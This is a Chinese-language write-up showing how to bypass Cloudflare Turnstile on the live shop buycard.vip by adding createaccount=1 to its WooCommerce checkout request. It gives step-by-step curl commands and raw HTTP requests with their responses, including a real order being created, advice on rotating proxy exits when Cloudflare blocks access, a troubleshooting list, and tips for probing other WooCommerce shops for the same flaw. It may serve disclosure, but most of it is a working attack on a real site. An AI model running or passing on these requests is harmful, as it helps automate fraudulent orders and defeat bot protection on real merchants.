# buycard.vip 结账 Turnstile 被 createaccount 分支短路并真实建成订单

## 一、结论

`POST https://buycard.vip/?wc-ajax=checkout` 的 Cloudflare Turnstile 服务端校验（siteverify）按客户端可控字段 `createaccount` 分支执行（PHP 真值判断 `if ($createaccount)`，不是 `=== '1'`）：

| `createaccount` | 分支 | 实测响应 |
|---|---|---|
| 不传 / 空串 / `0` | 结账分支，**执行 siteverify** | `200 / 205B` `{"result":"failure","messages":"...Please complete the security check and try again..."}` |
| 任意非空串（`1`、`garbage`、`zzz`…） | 注册分支，**完全不执行 siteverify** | 字段校验阶段 `200 / 444B`（Account username / Create account password / Verify your contact email 三条错误）；**真实已登录且邮箱已验证的 customer 会话**下直接 `200 / 125B` `{"result":"success","redirect":"https://cloud.quantapay.app/pay.php?session=cs_<...>","order_id":23954}` |

即：人机校验在 `createaccount=1` 分支被整体跳过，且该分支在满足会话/购物车/邮箱验证前置时可**真实建成订单**并进入第三方支付跳转。

同会话第二点（落单入口唯一性）：Store API `POST /wp-json/wc/store/v1/checkout?_envelope=1` 对**完整 body / 空 body `{}` / 无 body** 三态一律 `200 / 133B`，内层 `status=403`、`code=rest_forbidden`、`message="Sorry, you are not allowed to do that."` —— 这是代码级权限闸（早于参数校验），说明 legacy `wc-ajax=checkout` 分支是该会话下唯一且完全不校验人机验证的落单入口。

> 边界：已到第三方支付跳转，**未完成支付、未取到卡码**；不等于零元下单。判"绕过人机校验"与判"可获卡"必须分开。

## 二、前置条件

1. **出口 IP 未被 Cloudflare 拉黑**。本环境：直连 `--noproxy '*'` → `403 / 5664B` `Attention Required! | Cloudflare`；代理 `127.0.0.1:21103` → 连接失败（000）；仅 `http://127.0.0.1:17890` 得 `200 / 307315B` 正常首页。这是出口问题，不是目标行为。
2. **一个真实 customer 会话**：Cookie `wordpress_logged_in_*` + `wordpress_sec_*`；该账号**邮箱已验证**（否则注册分支回 `Verify your contact email before creating an account.`，只到字段校验，不落单）。
3. **购物车 `items >= 1`**（`buycard_human_session` 仅在 items≥1 时下发）。
4. `/checkout/` 页面下发的当轮 `woocommerce-process-checkout-nonce`（每轮变化）。
5. 不需要真实 Turnstile token、不需要 `buycard_human_context`。

## 三、复现步骤

```bash
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'
PX='-x http://127.0.0.1:17890'      # 出口按实际可用代理替换
T=https://buycard.vip
```

### 0) 可达性自证

```bash
curl -sk -m 20 -A "$UA" $PX -o /dev/null -w '%{http_code} %{size_download}\n' "$T/wp-links-opml.php"
# 期望 200 / 186B。403 "Attention Required" = 出口被封，换出口重来。
```

### 1) 登录态加车

```http
POST /wp-json/wc/store/v1/cart/add-item HTTP/1.1
Host: buycard.vip
Cookie: wordpress_logged_in_*; wordpress_sec_*
Nonce: <wc/store nonce>
Cart-Token: <JWT，user_id=...>
Content-Type: application/x-www-form-urlencoded

id=11525&quantity=1&buycard_denomination=1&buycard_denomination_label=
```

```http
HTTP 201 / 4788B
{"items":[{"id":11525,"name":"Amazon Gift Card Egypt","item_data":[{"name":"Denomination","value":"EGP 1"}],"line_total":"2"}],
 "totals":{"total_items":"2","total_price":"22","...":{"payment-fee":"20"}}}
```

判据：`items` 长度 ≥1、`totals.total_price` 非空（本例 22 = 商品 2 + payment-fee 20）。

### 2) 取当轮结账 nonce

```bash
curl -sk -m 40 -A "$UA" $PX -c cj.txt -b cj.txt -o checkout.html "$T/checkout/"
NONCE=$(grep -o 'name="woocommerce-process-checkout-nonce" value="[^"]*"' checkout.html | sed 's/.*value="//;s/"//')
```

同时确认 `Set-Cookie` 含 `buycard_human_session=<32hex>`、`woocommerce_items_in_cart=1`、`woocommerce_cart_hash=<hash>`、以及 `payment_method` 可见值（`quantapay`、`buycard_payermax`）。

### 3) 阴性对照 —— siteverify 生效

```http
POST /?wc-ajax=checkout HTTP/1.1
Host: buycard.vip
Content-Type: application/x-www-form-urlencoded
X-Requested-With: XMLHttpRequest
Cookie: （同会话）

billing_first_name=<t>&billing_last_name=<t>&billing_country=EG&billing_state=EGC&billing_city=Cairo&billing_address_1=<addr>&billing_postcode=11511&billing_phone=<phone>&billing_email=<account_email>&terms=1&terms-field=1&woocommerce-process-checkout-nonce=<NONCE>&payment_method=quantapay&cf-turnstile-response=
```

```http
HTTP 200 (205B, application/json)
{"result":"failure","messages":"\n<ul class=\"woocommerce-error\" role=\"alert\">\n\t<li>\n\t\tPlease complete the security check and try again.\t\t</li>\n\t</ul>\n","refresh":false,"reload":false}
```

`createaccount` 不传 / 传 `0` 结果相同。

### 4) 主证据 —— createaccount=1 完全跳过 Turnstile 并真实落单

同一请求体，只在末尾追加 `&createaccount=1`（任意非空串均可），`cf-turnstile-response` 仍留空、`buycard_human_context` 可完全不传：

```http
POST /?wc-ajax=checkout HTTP/1.1
Host: buycard.vip
Content-Type: application/x-www-form-urlencoded
X-Requested-With: XMLHttpRequest
Cookie: （同会话）

...同上 billing_* 与 amount/terms 字段...
&woocommerce-process-checkout-nonce=<NONCE>&payment_method=quantapay&createaccount=1&cf-turnstile-response=
```

```http
HTTP 200 (125B, application/json)
{"result":"success","redirect":"https://cloud.quantapay.app/pay.php?session=cs_<...>","order_id":23954}
```

判据：`result=success` + 真实 `order_id` + 第三方支付 `redirect` = **订单真实落库**，人机校验未执行。

### 5) 同会话 Store API 对照 —— 代码级权限闸

```http
POST /wp-json/wc/store/v1/checkout?_envelope=1 HTTP/1.1
Host: buycard.vip
Cookie: wordpress_logged_in_*; wordpress_sec_*
Nonce: <wc/store nonce>
Cart-Token: <JWT>
Content-Type: application/json

{}
```

```http
HTTP 200 / 133B
{"body":{"code":"rest_forbidden","message":"Sorry, you are not allowed to do that.","data":{"status":403}},"status":403}
```

完整 body / 空 body / 无 body 三态同形 → 该会话下 Store API 是权限闸先拒，**参数归因不成立**，`wc-ajax` 是唯一落单入口。

## 四、判据速查

| 观察 | 结论 |
|---|---|
| `205B` + `Please complete the security check and try again.` | 走到 siteverify 分支（`createaccount` 假值） |
| `444B` + 三条注册字段错误 | 走到注册分支，siteverify 被跳过，但未满足落单前置（未登录/邮箱未验证/字段缺失） |
| `125B` + `result:success` + `order_id` | 注册分支完全跳过人机校验并**真实建成订单** |
| `133B` + `rest_forbidden` | Store API 代码级权限闸（正常，作对照） |
| `205B` 与 `444B` 不可区分 | 补丁已打或行为改变，本结论不成立 |
| CF 挑战页 / 403 `Attention Required` | 出口被封，样本作废 |

## 五、常见失败原因

1. **CF 挡在门外**：直连或坏代理返回 403/5KB 挑战页 —— 先跑 `GET /wp-links-opml.php` 拿 200/186B 再谈结论。
2. **购物车为空**：`wc-ajax` 早退，拿不到计划中的响应；先用 `/wc/store/v1/cart` 确认 `items`。
3. **会话非真实 customer 或邮箱未验证**：注册分支只回 `Account username is a required field.` 等字段错误（444B），不会落单 —— 这是最常见的假阴性。
4. **nonce 过期**：`woocommerce-process-checkout-nonce` 每轮变化，必须从当轮 `/checkout/` 现取（加车用的 `buycard_vp_nonce` 才是全站静态，可复用）。
5. **把 `buycard_human_context` 当凭据**：它明文在 HTML 里，带不带都同响应，不是验证要素。
6. **只测空 token 不测差分**：必须做 `createaccount=0` 与 `createaccount=1` 的同请求对照，否则无法区分"Turnstile 从未接线"与"被短路由"。

## 六、局限与边界

- 本轮止步于第三方支付跳转页；**未完成支付、未收到礼品卡、未验证订单状态变更**，不能宣称零元或低价获卡。
- 订单金额由服务端正常计算（商品价 + payment fee），本缺陷只绕过人机校验，不等于支付校验绕过。
- 若后续要闭环，需继续验证：第三方支付回调是否校验金额/签名、订单支付后发卡条件、退款/撤销链。

## 七、证伪条件

1. `createaccount` 为任意非空值时响应重新出现 `Please complete the security check and try again.`；
2. `createaccount` 真假两档响应不再可区分；
3. `createaccount=1` 在满足前置的会话下不再返回 `result:success` / `order_id`；
4. 分叉被证实为缓存或边缘层伪造（本环境已排除：源站 `application/json`、`cf-cache-status: DYNAMIC`、独立 `cf-ray`）。

## 八、推广面

WooCommerce + Turnstile/reCAPTCHA 的通用形态：**siteverify 只挂在"访客结账"分支，"注册结账"分支（`createaccount` 为真）漏挂**。遇到 WP + Woo 商城时，优先枚举 `createaccount`、`ship_to_different_address`、`payment_method` 等客户端可控布尔开关，对同一请求做同请求差分。